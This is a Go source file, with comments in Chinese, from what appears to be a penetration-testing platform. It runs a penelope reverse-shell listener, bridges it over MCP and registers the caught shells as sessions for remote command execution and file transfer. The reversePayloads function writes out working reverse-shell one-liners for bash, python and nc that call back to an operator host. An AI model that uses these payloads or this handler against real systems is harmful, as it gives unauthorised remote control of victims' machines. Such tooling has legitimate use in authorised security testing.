// reverse.go 装配 penelope 反弹 shell handler（移植自 ARTEX 0.4.8 期 5）。
//
// 形态：受管 penelope 长寿命进程（MCP 仅绑 127.0.0.1 + 随机 Bearer token）+
// MCP 桥（把 penelope 会话同步进 sessions 台账 kind="reverse" 与进程内
// Registry）。同步后 session_exec/session_read/session_write 与内网页会话面板
// 自动可用，无需改前端。
//
// penelope MCP API 结论（承自 ARTEX 0.4.8 实测 + penelope.py MCPServer 源码）：
//   - 端点是 POST /（GET 405）；Authorization: Bearer <token>；响应普通 JSON
//     （非 SSE）；notification 回 202。
//   - 工具 6 个，结果均为单 text block 内嵌 JSON（isError 时 text 为 "Error: …"）：
//     list_sessions{} / get_session_info{session_id} / exec_in_session{session_id,command}
//     / kill_session{session_id} / upload_to_session{session_id,local_path,remote_path?}
//     / download_from_session{session_id,remote_path}
//   - 未知/已死会话是 JSON-RPC -32602；会话死亡即从 list_sessions 消失（watchdog 依据）。
//   - penelope 无回连口令：监听默认只绑 127.0.0.1，目标直连回连需显式 iface。
//
// 与 ARTEX 的差异（KAIYANG 适配）：
//   - 没有 config.TempDirUnder / portaudit：写文件用 os.MkdirTemp；监听口不做
//     /proc 绑定核对（见 waitReady 注释）。
//   - sessions 表通过 vault 存连接参数，但 penelope 会话不可恢复（活在进程内存
//     里），因此 CredentialID=0；session_api.go 对 kind=reverse 跳过 vault 读取并
//     在重启时如实标 dead。
//   - mcphttp 的拨号守卫默认拒绝回环地址（防止任意 MCP URL 变 SSRF），而 penelope
//     MCP 恰恰只绑 127.0.0.1。这里用本文件内的最小 JSON-RPC 客户端直连回环，
//     不全局打开 KAIYANG_MCP_ALLOW_LOCAL。
package server

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"time"

	"github.com/3169417664/kaiyang/agent"
	"github.com/3169417664/kaiyang/db"
	"github.com/3169417664/kaiyang/session"
)

const (
	// reverseSyncInterval 是 handler 存活期间会话同步（watchdog）的轮询间隔。
	reverseSyncInterval = 10 * time.Second
	// reverseStartTimeout 是等 penelope 的 MCP 就绪的上限。
	reverseStartTimeout = 15 * time.Second
	// defaultReversePort 是 reverse_listen 未指定端口时的默认反弹监听口。
	defaultReversePort = 4444

	reverseSessionKind  = "reverse"
	reverseSessionAlive = "alive"
	reverseSessionDead  = "dead"
)

// mcpCaller 是 reverseShell 依赖的最小 MCP 调用面（*penMCPClient 满足；
// 单测注入假实现）。
type mcpCaller interface {
	Call(ctx context.Context, tool string, args any) (string, error)
}

// mcpCallFunc 把 handler 的 mcpCall 方法（带重连）适配成 mcpCaller。
// 反向 shell 拿到的是「已带连接修复的调用面」，而不是裸客户端。
type mcpCallFunc func(ctx context.Context, tool string, args any) (string, error)

func (f mcpCallFunc) Call(ctx context.Context, tool string, args any) (string, error) {
	return f(ctx, tool, args)
}

// penSession 是 penelope list_sessions/get_session_info 一条会话的投影。
type penSession struct {
	ID       int    `json:"id"`
	Name     string `json:"name"`
	IP       string `json:"ip"`
	Port     int    `json:"port"`
	OS       string `json:"OS"`
	Type     string `json:"type"`
	User     string `json:"user"`
	Source   string `json:"source"`
	Hostname string `json:"hostname,omitempty"`
	System   string `json:"system,omitempty"`
	Arch     string `json:"arch,omitempty"`
	CWD      string `json:"cwd,omitempty"`
}

// --- 内嵌 JSON text block 解析（纯函数，可测） ---

// parsePenSessions 解析 list_sessions 的 text block。
func parsePenSessions(text string) ([]penSession, error) {
	var res struct {
		Sessions []penSession `json:"sessions"`
	}
	if err := json.Unmarshal([]byte(text), &res); err != nil {
		return nil, fmt.Errorf("list_sessions 返回解析失败: %w", err)
	}
	return res.Sessions, nil
}

// parsePenInfo 解析 get_session_info 的 text block。
func parsePenInfo(text string) (*penSession, error) {
	var ps penSession
	if err := json.Unmarshal([]byte(text), &ps); err != nil {
		return nil, fmt.Errorf("get_session_info 返回解析失败: %w", err)
	}
	return &ps, nil
}

// parseExecOutput 解析 exec_in_session 的 text block:{"output":…} 或 {"error":…}。
func parseExecOutput(text string) (string, error) {
	var res struct {
		Output string `json:"output"`
		Error  string `json:"error"`
	}
	if err := json.Unmarshal([]byte(text), &res); err != nil {
		return "", fmt.Errorf("exec_in_session 返回解析失败: %w", err)
	}
	if res.Error != "" {
		return "", errors.New(res.Error)
	}
	return res.Output, nil
}

// parseStringList 解析 {"downloaded":[…]} / {"uploaded":[…]} 这类单键字符串列表。
func parseStringList(key, text string) ([]string, error) {
	var res map[string]json.RawMessage
	if err := json.Unmarshal([]byte(text), &res); err != nil {
		return nil, fmt.Errorf("%s 返回解析失败: %w", key, err)
	}
	raw, ok := res[key]
	if !ok {
		return nil, fmt.Errorf("%s 返回缺 %q 键: %s", key, key, truncateForLog(text, 200))
	}
	var out []string
	if err := json.Unmarshal(raw, &out); err != nil {
		return nil, fmt.Errorf("%s 列表解析失败: %w", key, err)
	}
	return out, nil
}

// splitRemotePath 拆目标侧绝对路径为（目录, basename）：/a/b/c → (/a/b, c)；
// 无目录部分时 dir 为空（= 会话 cwd）。仅 Unix 形态（penelope 文件传输面向 Unix 目标）。
func splitRemotePath(p string) (dir, base string) {
	p = strings.TrimSpace(p)
	i := strings.LastIndexByte(p, '/')
	if i < 0 {
		return "", p
	}
	if i == 0 {
		return "/", p[1:]
	}
	return p[:i], p[i+1:]
}

// diffPenSessions 对比 penelope 活会话 id 集与已登记映射（penID→dbID），返回需要
// 新登记的 id 与已消失（应标 dead）的映射。纯函数，可测。
func diffPenSessions(active []int, known map[int]int64) (newIDs []int, dead map[int]int64) {
	seen := map[int]bool{}
	for _, id := range active {
		seen[id] = true
		if _, ok := known[id]; !ok {
			newIDs = append(newIDs, id)
		}
	}
	dead = map[int]int64{}
	for id, dbID := range known {
		if !seen[id] {
			dead[id] = dbID
		}
	}
	return newIDs, dead
}

// reversePayloads 生成常用回连 payload（host 由 ResolveConnectBack 解析）。
func reversePayloads(host string, port int) map[string]string {
	return map[string]string{
		"bash":   fmt.Sprintf("bash -i >& /dev/tcp/%s/%d 0>&1", host, port),
		"python": fmt.Sprintf(`python3 -c 'import socket,os,pty;s=socket.socket();s.connect((%q,%d));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'`, host, port),
		"nc":     fmt.Sprintf("rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc %s %d >/tmp/f", host, port),
	}
}

// --- 最小回环 MCP 客户端 ---
//
// penelope 的 MCP 只监听 127.0.0.1。mcphttp 的拨号守卫会拒绝回环地址（那是
// 防止任意 MCP URL 变 SSRF 的正确默认），若为 penelope 全局打开
// KAIYANG_MCP_ALLOW_LOCAL=1，会把所有 MCP 配置的本机拨号一起放开。因此这里
// 只实现 penelope 需要的两个方法（initialize 握手 + tools/call），URL/令牌
// 全部由本进程生成，不接受外部输入。

type penRPCRequest struct {
	JSONRPC string `json:"jsonrpc"`
	ID      int    `json:"id,omitempty"`
	Method  string `json:"method"`
	Params  any    `json:"params,omitempty"`
}

type penRPCResponse struct {
	JSONRPC string          `json:"jsonrpc"`
	ID      int             `json:"id"`
	Result  json.RawMessage `json:"result"`
	Error   *struct {
		Code    int    `json:"code"`
		Message string `json:"message"`
	} `json:"error"`
}

// penToolError 标记「HTTP/协议成功、但工具本身返回 isError」。这类错误不能
// 触发重连重试：exec 可能已经在目标侧执行过，重试会重复执行命令。
type penToolError struct{ msg string }

func (e *penToolError) Error() string { return e.msg }

type penMCPClient struct {
	url   string
	token string
	hc    *http.Client

	mu     sync.Mutex
	nextID int
}

func newPenMCPClient(url, token string) *penMCPClient {
	return &penMCPClient{url: url, token: token, hc: &http.Client{}}
}

func (c *penMCPClient) post(ctx context.Context, body penRPCRequest, expectResp bool) (*penRPCResponse, error) {
	data, err := json.Marshal(body)
	if err != nil {
		return nil, err
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, c.url, bytes.NewReader(data))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json")
	req.Header.Set("MCP-Protocol-Version", "2025-06-18")
	req.Header.Set("Authorization", "Bearer "+c.token)
	resp, err := c.hc.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 2048))
		return nil, fmt.Errorf("penelope mcp http %d: %s", resp.StatusCode, strings.TrimSpace(string(b)))
	}
	if !expectResp {
		_, _ = io.Copy(io.Discard, resp.Body)
		return nil, nil
	}
	var out penRPCResponse
	if err := json.NewDecoder(resp.Body).Decode(&out); err != nil {
		return nil, fmt.Errorf("penelope mcp 响应解析失败: %w", err)
	}
	return &out, nil
}

func (c *penMCPClient) call(ctx context.Context, method string, params any) (json.RawMessage, error) {
	c.mu.Lock()
	c.nextID++
	id := c.nextID
	c.mu.Unlock()
	resp, err := c.post(ctx, penRPCRequest{JSONRPC: "2.0", ID: id, Method: method, Params: params}, true)
	if err != nil {
		return nil, err
	}
	if resp == nil {
		return nil, fmt.Errorf("penelope mcp: %s 空响应", method)
	}
	if resp.Error != nil {
		return nil, fmt.Errorf("penelope mcp rpc error %d: %s", resp.Error.Code, resp.Error.Message)
	}
	return resp.Result, nil
}

func (c *penMCPClient) initialize(ctx context.Context) error {
	if _, err := c.call(ctx, "initialize", map[string]any{
		"protocolVersion": "2025-06-18",
		"capabilities":    map[string]any{},
		"clientInfo":      map[string]any{"name": "kaiyang", "version": "0.1"},
	}); err != nil {
		return err
	}
	_, err := c.post(ctx, penRPCRequest{JSONRPC: "2.0", Method: "notifications/initialized", Params: map[string]any{}}, false)
	return err
}

// Call invokes one penelope tool and returns the concatenated text block.
func (c *penMCPClient) Call(ctx context.Context, tool string, args any) (string, error) {
	raw, err := c.call(ctx, "tools/call", map[string]any{"name": tool, "arguments": args})
	if err != nil {
		return "", err
	}
	var res struct {
		Content []struct {
			Type string `json:"type"`
			Text string `json:"text"`
		} `json:"content"`
		IsError bool `json:"isError"`
	}
	if err := json.Unmarshal(raw, &res); err != nil {
		return "", fmt.Errorf("penelope mcp: 工具结果解析失败: %w", err)
	}
	var text strings.Builder
	for _, blk := range res.Content {
		text.WriteString(blk.Text)
	}
	if res.IsError {
		return text.String(), &penToolError{msg: fmt.Sprintf("penelope 工具 %q 返回错误: %s", tool, text.String())}
	}
	return text.String(), nil
}

// --- PenelopeHandler：受管 penelope 进程（单例懒起） ---

// PenelopeHandler 是平台侧反弹 shell handler：受管拉起的 penelope 长寿命进程
// （受管资源原则：进程/端口/日志全部登记台账，平台回收）。MCP 只绑 127.0.0.1
// + 随机 Bearer token；反弹监听口由调用方显式指定绑定地址。
// penCaller 是 penelope 两条通道（HTTP MCP / Unix socket）的统一调用面。
type penCaller interface {
	Call(ctx context.Context, tool string, args any) (string, error)
}

type PenelopeHandler struct {
	bgCtx   context.Context
	dataDir string
	binPath string
	python  string
	store   *db.SessionStore
	reg     *session.Registry
	assets  *db.AssetStore

	ensureMu sync.Mutex // 串行化 ensure：两个并发 reverse_listen 不能各起一个 penelope

	mu      sync.Mutex
	cmd     *exec.Cmd
	mcp     penCaller
	mcpURL  string
	token   string
	mcpPort int
	// transport: "http"（支持 --mcp-host 的版本）| "socket"（0.21+ 的 Unix socket）
	transport   string
	sockPath    string
	homeDir     string
	listenPort  int
	listenIface string
	running     bool
	taskID      int64
	intentID    int64
	pen         map[int]int64 // penelope 会话 id → sessions 表 id
	syncStop    context.CancelFunc
}

// newPenelopeHandler 构造 handler（不起进程）。binPath 解析：
// KAIYANG_PENELOPE_PATH > dataDir/tools/penelope.py；解释器：
// KAIYANG_PENELOPE_PYTHON > python3 > python。
func newPenelopeHandler(bgCtx context.Context, dataDir string, store *db.SessionStore, reg *session.Registry, assets *db.AssetStore) *PenelopeHandler {
	binPath := strings.TrimSpace(os.Getenv("KAIYANG_PENELOPE_PATH"))
	if binPath == "" {
		binPath = filepath.Join(dataDir, "tools", "penelope.py")
	}
	return &PenelopeHandler{
		bgCtx: bgCtx, dataDir: dataDir, binPath: binPath, python: resolvePenelopePython(),
		store: store, reg: reg, assets: assets, pen: map[int]int64{},
	}
}

// resolvePenelopePython 选解释器。Windows 上常常只有 python.exe 而没有
// python3，硬编码 python3 会让 handler 在能用的机器上报「找不到解释器」。
func resolvePenelopePython() string {
	if v := strings.TrimSpace(os.Getenv("KAIYANG_PENELOPE_PYTHON")); v != "" {
		return v
	}
	for _, cand := range []string{"python3", "python"} {
		if p, err := exec.LookPath(cand); err == nil {
			return p
		}
	}
	return "python3"
}

// logPath 是本 handler 进程日志（台账：日志文件落 dataDir/reverse/）。
func (h *PenelopeHandler) logPath(port int) string {
	return filepath.Join(h.dataDir, "reverse", fmt.Sprintf("penelope-%d.log", port))
}

// penelopeMCPMode 静态判定脚本支持哪条 MCP 通道。
//
//   - "http"  ：脚本声明了 --mcp-host/--mcp-port/--mcp-token（ARTEX 参照实现
//     所针对的那版，MCP 走 127.0.0.1:port + Bearer）；
//   - "socket"：脚本里有 Unix socket MCP（0.21+：$HOME/.penelope/mcp.sock，
//     无参数、启动即开）。
//
// 只读源码做文本判断，不执行第三方脚本；都不匹配就报错让操作员换脚本。
func penelopeMCPMode(path string) (string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return "", err
	}
	if bytes.Contains(data, []byte("--mcp-host")) && bytes.Contains(data, []byte("--mcp-port")) {
		return "http", nil
	}
	if bytes.Contains(data, []byte("_mcp_socket_server")) || bytes.Contains(data, []byte("mcp.sock")) {
		return "socket", nil
	}
	return "", fmt.Errorf("penelope.py 既没有 --mcp-host/--mcp-port，也没有 Unix socket MCP（%s）："+
		"请换用 0.21+ 或支持 --mcp HTTP 的版本，并用 KAIYANG_PENELOPE_PATH 指向它", path)
}

// ensure 单例懒起：已运行且监听参数一致直接返回；参数不一致报带现状的错
// （单 handler 单监听口，不悄悄换端口）。进程死亡后经 onExit 清理，下次
// ensure 重起（死亡重生：会话不装活，重生=让目标再次回连）。
func (h *PenelopeHandler) ensure(ctx context.Context, listenPort int, iface string, taskID, intentID int64) error {
	h.ensureMu.Lock()
	defer h.ensureMu.Unlock()

	h.mu.Lock()
	if h.running {
		if listenPort != h.listenPort || iface != h.listenIface {
			cur1, cur2 := h.listenPort, h.listenIface
			h.mu.Unlock()
			return fmt.Errorf("penelope handler 已在 %s:%d 监听（单例 handler 不支持多监听口）；"+
				"直接用该端口回连，或先重启平台再换端口", cur2, cur1)
		}
		h.taskID, h.intentID = taskID, intentID
		h.mu.Unlock()
		return nil
	}
	h.mu.Unlock()

	if _, err := os.Stat(h.binPath); err != nil {
		return fmt.Errorf("penelope 未安装：预期路径 %s（%v）；把 penelope.py 放到该路径，"+
			"或设置 KAIYANG_PENELOPE_PATH 指向它", h.binPath, err)
	}
	mode, err := penelopeMCPMode(h.binPath)
	if err != nil {
		return err
	}
	if _, err := exec.LookPath(h.python); err != nil {
		return fmt.Errorf("找不到 Python 解释器 %q（设置 KAIYANG_PENELOPE_PYTHON 指向 python3/python）", h.python)
	}

	var mcpPort int
	var token, sockPath, homeDir string
	if mode == "http" {
		// MCP 端口：挑一个空闲 loopback 端口（先占后放，penelope 随即绑定；竞态窗口可接受）。
		mcpPort, err = freeLoopbackPort()
		if err != nil {
			return err
		}
		tokenBuf := make([]byte, 24)
		if _, err := rand.Read(tokenBuf); err != nil {
			return fmt.Errorf("MCP token 生成失败: %w", err)
		}
		token = hex.EncodeToString(tokenBuf)
	} else {
		// socket 通道：penelope 用 $HOME/.penelope/mcp.sock。给 handler 一个
		// 专属 HOME（dataDir/reverse/home-<port>），避免与操作员自己的 ~/.penelope
		// 撞车，也让多个监听口互不干扰。
		homeDir = filepath.Join(h.dataDir, "reverse", fmt.Sprintf("home-%d", listenPort))
		if err := os.MkdirAll(homeDir, 0o700); err != nil {
			return fmt.Errorf("penelope HOME 目录创建失败: %w", err)
		}
		sockPath = filepath.Join(homeDir, ".penelope", "mcp.sock")
	}

	if err := os.MkdirAll(filepath.Join(h.dataDir, "reverse"), 0o700); err != nil {
		return fmt.Errorf("handler 日志目录创建失败: %w", err)
	}
	logFile, err := os.OpenFile(h.logPath(listenPort), os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o600)
	if err != nil {
		return fmt.Errorf("handler 日志文件创建失败: %w", err)
	}

	args := []string{h.binPath, "-p", fmt.Sprint(listenPort), "-i", iface,
		"-C", // no-attach：无 TTY，新会话不进入交互菜单（菜单会消费 stdin）
	}
	if mode == "http" {
		args = append(args, "--mcp", "--mcp-host", "127.0.0.1",
			"--mcp-port", fmt.Sprint(mcpPort), "--mcp-token", token)
	}
	cmd := exec.Command(h.python, args...)
	if mode == "socket" {
		cmd.Env = append(os.Environ(), "HOME="+homeDir)
		// penelope 0.21 在**导入期**就执行 termios.tcgetattr(sys.stdin)，没有 TTY
		// 直接抛「Inappropriate ioctl for device」退出（2026-12-12 在 .85 复现）。
		// systemd 下没有 TTY，所以用 script(1) 分配一个伪终端把它包起来：
		// Linux util-linux 是 `script -qfc "<cmd>" /dev/null`，BSD/macOS 是
		// `script -q /dev/null <cmd> <args...>`。两者语义一样：pty + 丢弃转录。
		if scriptBin, serr := exec.LookPath("script"); serr == nil {
			if runtime.GOOS == "darwin" {
				bsdArgs := append([]string{"-q", "/dev/null", h.python}, args...)
				cmd = exec.Command(scriptBin, bsdArgs...)
			} else {
				quoted := make([]string, 0, len(args)+1)
				quoted = append(quoted, shellQuote(h.python))
				for _, a := range args {
					quoted = append(quoted, shellQuote(a))
				}
				cmd = exec.Command(scriptBin, "-qfc", strings.Join(quoted, " "), "/dev/null")
			}
			cmd.Env = append(os.Environ(), "HOME="+homeDir)
		} else {
			// 没有 script 就不硬跑：没 TTY 的 penelope 必崩，报清楚比反复拉起强。
			_ = logFile.Close()
			return fmt.Errorf("penelope 需要伪终端，但系统没有 script(1)（util-linux）：" +
				"安装 util-linux，或改用支持 --mcp HTTP 的 penelope 版本")
		}
	}
	cmd.Stdout, cmd.Stderr = logFile, logFile
	if err := cmd.Start(); err != nil {
		_ = logFile.Close()
		return fmt.Errorf("penelope 拉起失败（%s %s）: %w", h.python, h.binPath, err)
	}

	h.mu.Lock()
	h.cmd, h.token, h.mcpPort = cmd, token, mcpPort
	h.transport, h.sockPath, h.homeDir = mode, sockPath, homeDir
	h.listenPort, h.listenIface = listenPort, iface
	if mode == "http" {
		h.mcpURL = fmt.Sprintf("http://127.0.0.1:%d/", mcpPort)
	}
	h.taskID, h.intentID = taskID, intentID
	h.pen = map[int]int64{}
	h.running = true
	h.mu.Unlock()

	// 进程看护：退出即清理台账（会话诚实标 dead），不装活。
	go func() {
		err := cmd.Wait()
		_ = logFile.Close()
		h.onExit(err)
	}()

	// 等 MCP 就绪。监听口不做 /proc 绑定核对：KAIYANG 没有 portaudit，且向反弹
	// 监听口拨 TCP 会被 penelope 当成一条新回连（反而制造脏会话）。端口被占时
	// penelope 通常在 bind 阶段就退出，下面的进程存活检查会如实报错。
	if err := h.waitReady(ctx, listenPort); err != nil {
		_ = cmd.Process.Kill()
		return err
	}

	syncCtx, cancel := context.WithCancel(h.bgCtx)
	h.mu.Lock()
	h.syncStop = cancel
	h.mu.Unlock()
	go h.syncLoop(syncCtx)
	if mode == "http" {
		log.Printf("[reverse] penelope handler 已起：监听 %s:%d，MCP http 127.0.0.1:%d，日志 %s",
			iface, listenPort, mcpPort, h.logPath(listenPort))
	} else {
		log.Printf("[reverse] penelope handler 已起：监听 %s:%d，MCP unix %s，日志 %s",
			iface, listenPort, sockPath, h.logPath(listenPort))
	}
	return nil
}

func (h *PenelopeHandler) isRunning() bool {
	h.mu.Lock()
	defer h.mu.Unlock()
	return h.running
}

// waitReady 轮询 MCP initialize，直到就绪或超时/进程退出。
func (h *PenelopeHandler) waitReady(ctx context.Context, listenPort int) error {
	logPath := h.logPath(listenPort)
	deadline := time.Now().Add(reverseStartTimeout)
	var lastErr error
	for time.Now().Before(deadline) {
		if !h.isRunning() {
			return fmt.Errorf("penelope 启动后退出，日志: %s", logPath)
		}
		actx, cancel := context.WithTimeout(ctx, 3*time.Second)
		_, err := h.connectMCP(actx)
		cancel()
		if err == nil {
			// MCP 可用已是最低健康线；再留一个短窗口让监听口完成 bind。
			time.Sleep(300 * time.Millisecond)
			if !h.isRunning() {
				return fmt.Errorf("penelope 在监听口就绪前退出（端口被占？），日志: %s", logPath)
			}
			return nil
		}
		lastErr = err
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-time.After(300 * time.Millisecond):
		}
	}
	if lastErr == nil {
		lastErr = errors.New("未知错误")
	}
	return fmt.Errorf("penelope MCP %v 内未就绪: %w（日志: %s）", reverseStartTimeout, lastErr, logPath)
}

// connectMCP 建（或重建）MCP 客户端。HTTP 通道做 initialize 握手；socket
// 通道直接发一次 list_sessions 探活（它没有握手协议）。
func (h *PenelopeHandler) connectMCP(ctx context.Context) (penCaller, error) {
	h.mu.Lock()
	transport, url, token, sock := h.transport, h.mcpURL, h.token, h.sockPath
	h.mu.Unlock()
	if transport == "" {
		return nil, errors.New("handler 未启动")
	}
	if transport == "socket" {
		mc := newPenSockClient(sock)
		if err := mc.ping(ctx); err != nil {
			return nil, err
		}
		h.mu.Lock()
		h.mcp = mc
		h.mu.Unlock()
		return mc, nil
	}
	if url == "" {
		return nil, errors.New("handler 未启动")
	}
	mc := newPenMCPClient(url, token)
	if err := mc.initialize(ctx); err != nil {
		return nil, err
	}
	h.mu.Lock()
	h.mcp = mc
	h.mu.Unlock()
	return mc, nil
}

// mcpCall 调一次 penelope MCP 工具；仅连接类错误（进程重启后旧客户端失效）
// 重建客户端重试一次。工具层 isError 不重试——exec 可能已执行，重试会重复执行。
func (h *PenelopeHandler) mcpCall(ctx context.Context, tool string, args any) (string, error) {
	h.mu.Lock()
	mc := h.mcp
	h.mu.Unlock()
	if mc == nil {
		return "", errors.New("penelope MCP 未连接（handler 未启动？）")
	}
	out, err := mc.Call(ctx, tool, args)
	if err == nil {
		return out, nil
	}
	var te *penToolError
	if errors.As(err, &te) {
		return "", err
	}
	nm, nerr := h.connectMCP(ctx)
	if nerr != nil {
		return "", err
	}
	return nm.Call(ctx, tool, args)
}

// onExit 进程退出清理：停同步循环、全部已登记会话诚实标 dead。
func (h *PenelopeHandler) onExit(waitErr error) {
	h.mu.Lock()
	if !h.running {
		h.mu.Unlock()
		return
	}
	h.running = false
	dead := make([]int64, 0, len(h.pen))
	for _, dbID := range h.pen {
		dead = append(dead, dbID)
	}
	h.pen = map[int]int64{}
	if h.syncStop != nil {
		h.syncStop()
		h.syncStop = nil
	}
	h.mu.Unlock()

	for _, dbID := range dead {
		if h.store != nil {
			if err := h.store.UpdateStatus(h.bgCtx, dbID, reverseSessionDead, "penelope 进程退出"); err != nil {
				log.Printf("[reverse] 会话 %d 标 dead 失败: %v", dbID, err)
			}
		}
		if h.reg != nil {
			h.reg.Remove(dbID)
		}
	}
	// socket 文件不会随进程消失自动删除（unlink 在下次启动时才会发生），
	// 这里主动清掉，避免下次启动前有客户端连到死 socket。
	h.mu.Lock()
	sock := h.sockPath
	h.mu.Unlock()
	if sock != "" {
		_ = os.Remove(sock)
	}
	log.Printf("[reverse] penelope handler 退出（%v），%d 条会话标 dead；下次 reverse_listen 自动重起",
		waitErr, len(dead))
}

// close 平台退出时回收受管进程（受管资源原则：平台回收，不留孤儿）。
func (h *PenelopeHandler) close() {
	h.mu.Lock()
	cmd, running := h.cmd, h.running
	h.mu.Unlock()
	if !running || cmd == nil || cmd.Process == nil {
		return
	}
	_ = cmd.Process.Kill() // 余下清理由 Wait 看护 goroutine（onExit）完成
}

// syncLoop 会话同步 watchdog：周期性 SyncSessions（新会话登记、消失会话标 dead）。
func (h *PenelopeHandler) syncLoop(ctx context.Context) {
	t := time.NewTicker(reverseSyncInterval)
	defer t.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-t.C:
			if _, err := h.SyncSessions(ctx); err != nil {
				log.Printf("[reverse] 会话同步失败: %v", err)
			}
		}
	}
}

// SyncSessions 对账 penelope 会话与 sessions 台账：新会话落库 + 注册进 Registry
// （kind="reverse"）；消失会话标 dead 并移出 Registry。返回当前活会话数。
func (h *PenelopeHandler) SyncSessions(ctx context.Context) (int, error) {
	out, err := h.mcpCall(ctx, "list_sessions", map[string]any{})
	if err != nil {
		return 0, fmt.Errorf("list_sessions: %w", err)
	}
	sessions, err := parsePenSessions(out)
	if err != nil {
		return 0, err
	}
	active := make([]int, 0, len(sessions))
	for _, ps := range sessions {
		active = append(active, ps.ID)
	}
	h.mu.Lock()
	newIDs, dead := diffPenSessions(active, h.pen)
	h.mu.Unlock()

	for penID, dbID := range dead {
		if h.store != nil {
			if err := h.store.UpdateStatus(ctx, dbID, reverseSessionDead, "penelope 会话已消失"); err != nil {
				log.Printf("[reverse] 会话 %d 标 dead 失败: %v", dbID, err)
			}
		}
		if h.reg != nil {
			h.reg.Remove(dbID)
		}
		h.mu.Lock()
		delete(h.pen, penID)
		h.mu.Unlock()
		log.Printf("[reverse] 会话 %d（penelope #%d）已消失，台账标 dead", dbID, penID)
	}
	for _, penID := range newIDs {
		if err := h.registerPenSession(ctx, penID); err != nil {
			log.Printf("[reverse] penelope 会话 #%d 登记失败: %v", penID, err)
		}
	}
	h.mu.Lock()
	n := len(h.pen)
	h.mu.Unlock()
	return n, nil
}

// registerPenSession 取会话详情 → 落库（kind=reverse）→ Session 适配器进 Registry。
func (h *PenelopeHandler) registerPenSession(ctx context.Context, penID int) error {
	out, err := h.mcpCall(ctx, "get_session_info", map[string]any{"session_id": penID})
	if err != nil {
		return fmt.Errorf("get_session_info: %w", err)
	}
	ps, err := parsePenInfo(out)
	if err != nil {
		return err
	}
	h.mu.Lock()
	taskID := h.taskID
	h.mu.Unlock()
	if h.store == nil {
		return errors.New("sessions 台账未就绪")
	}

	// 回连源 IP 常能对应到任务范围内的资产：命中就绑定，证据链/报告锚定更准。
	// 未命中（NAT/多跳）保持 0，session_api.go 对 reverse 会话放宽资产级校验。
	var assetID int64
	if h.assets != nil && taskID > 0 && net.ParseIP(ps.IP) != nil {
		if found, ferr := h.assets.QueryDSLInScope("ip=="+ps.IP, "", taskID, 5, 0); ferr == nil && len(found) > 0 {
			assetID = found[0].ID
		}
	}
	platform := strings.ToLower(strings.TrimSpace(ps.System))
	if platform == "" {
		platform = strings.ToLower(strings.TrimSpace(ps.OS))
	}
	if platform == "" {
		platform = "unix"
	}
	name := strings.TrimSpace(ps.Name)
	if name == "" {
		name = net.JoinHostPort(ps.IP, fmt.Sprint(ps.Port))
	}
	dbID, err := h.store.Create(ctx, db.SessionCreate{
		TaskID: taskID, AssetID: assetID, Name: name, Kind: reverseSessionKind,
		URL:      fmt.Sprintf("reverse://%s", net.JoinHostPort(ps.IP, fmt.Sprint(ps.Port))),
		Host:     ps.IP,
		Platform: platform,
		Note:     fmt.Sprintf("penelope 会话 #%d（MCP 桥接；进程内存态，平台重启不可恢复）", ps.ID),
		Status:   reverseSessionAlive,
		// penelope 会话没有可恢复的连接参数，不建 vault 凭据。
		CredentialID: 0,
	})
	if err != nil {
		return fmt.Errorf("落库失败: %w", err)
	}
	h.mu.Lock()
	home := h.homeDir
	h.mu.Unlock()
	sh := &reverseShell{
		id: dbID, penID: ps.ID, name: ps.Name,
		user: ps.User, os: ps.OS, homeDir: home, caller: mcpCallFunc(h.mcpCall),
	}
	if h.reg != nil {
		h.reg.Add(sh)
	}
	h.mu.Lock()
	h.pen[ps.ID] = dbID
	h.mu.Unlock()
	log.Printf("[reverse] 新会话登记：db #%d ← penelope #%d %s %s@%s（%s %s）",
		dbID, ps.ID, ps.Name, ps.User, ps.IP, ps.OS, ps.Arch)
	return nil
}

// freeLoopbackPort 挑一个空闲 loopback TCP 端口（先占后放）。
func freeLoopbackPort() (int, error) {
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		return 0, fmt.Errorf("空闲 MCP 端口分配失败: %w", err)
	}
	defer l.Close()
	return l.Addr().(*net.TCPAddr).Port, nil
}

// --- reverseShell：Session 接口适配器（经 penelope MCP 操作目标侧） ---

// reverseShell 把一条 penelope 反弹会话适配成 session.Session：Exec 经
// exec_in_session；ReadFile 经 download_from_session（penelope 落本地后读回）；
// WriteFile 经 upload_to_session（先写本地临时文件，remote_path 必须是目录）。
type reverseShell struct {
	id    int64
	penID int
	name  string
	user  string
	os    string
	// homeDir 是 penelope 进程的 HOME（socket 通道专用；留空表示用真实 HOME）。
	// 下载文件必须落在这个 HOME 的 .penelope 下，见 assertDownloadPath。
	homeDir string
	caller  mcpCaller

	execMu sync.Mutex // 同会话执行串行：shell 有状态（cwd），并发 exec 会串台
}

func (sh *reverseShell) ID() int64    { return sh.id }
func (sh *reverseShell) Kind() string { return reverseSessionKind }

// Test 连通性探测：echo 哨兵，回显含哨兵才算活。
func (sh *reverseShell) Test(ctx context.Context) error {
	b := make([]byte, 6)
	if _, err := rand.Read(b); err != nil {
		return fmt.Errorf("session test: 哨兵生成失败: %w", err)
	}
	sentinel := "kaiyang_pen_" + hex.EncodeToString(b)
	stdout, _, err := sh.Exec(ctx, "echo "+sentinel, 10*time.Second)
	if err != nil {
		return err
	}
	if !strings.Contains(stdout, sentinel) {
		return errors.New("session test: 哨兵未回显（会话可能已死或被劫持）")
	}
	return nil
}

// Exec 经 exec_in_session 在目标侧执行。penelope 通道 stdout/stderr 已合并，
// stderr 恒为空（与 Session 契约一致）。超时只断 HTTP 等待——penelope 侧命令
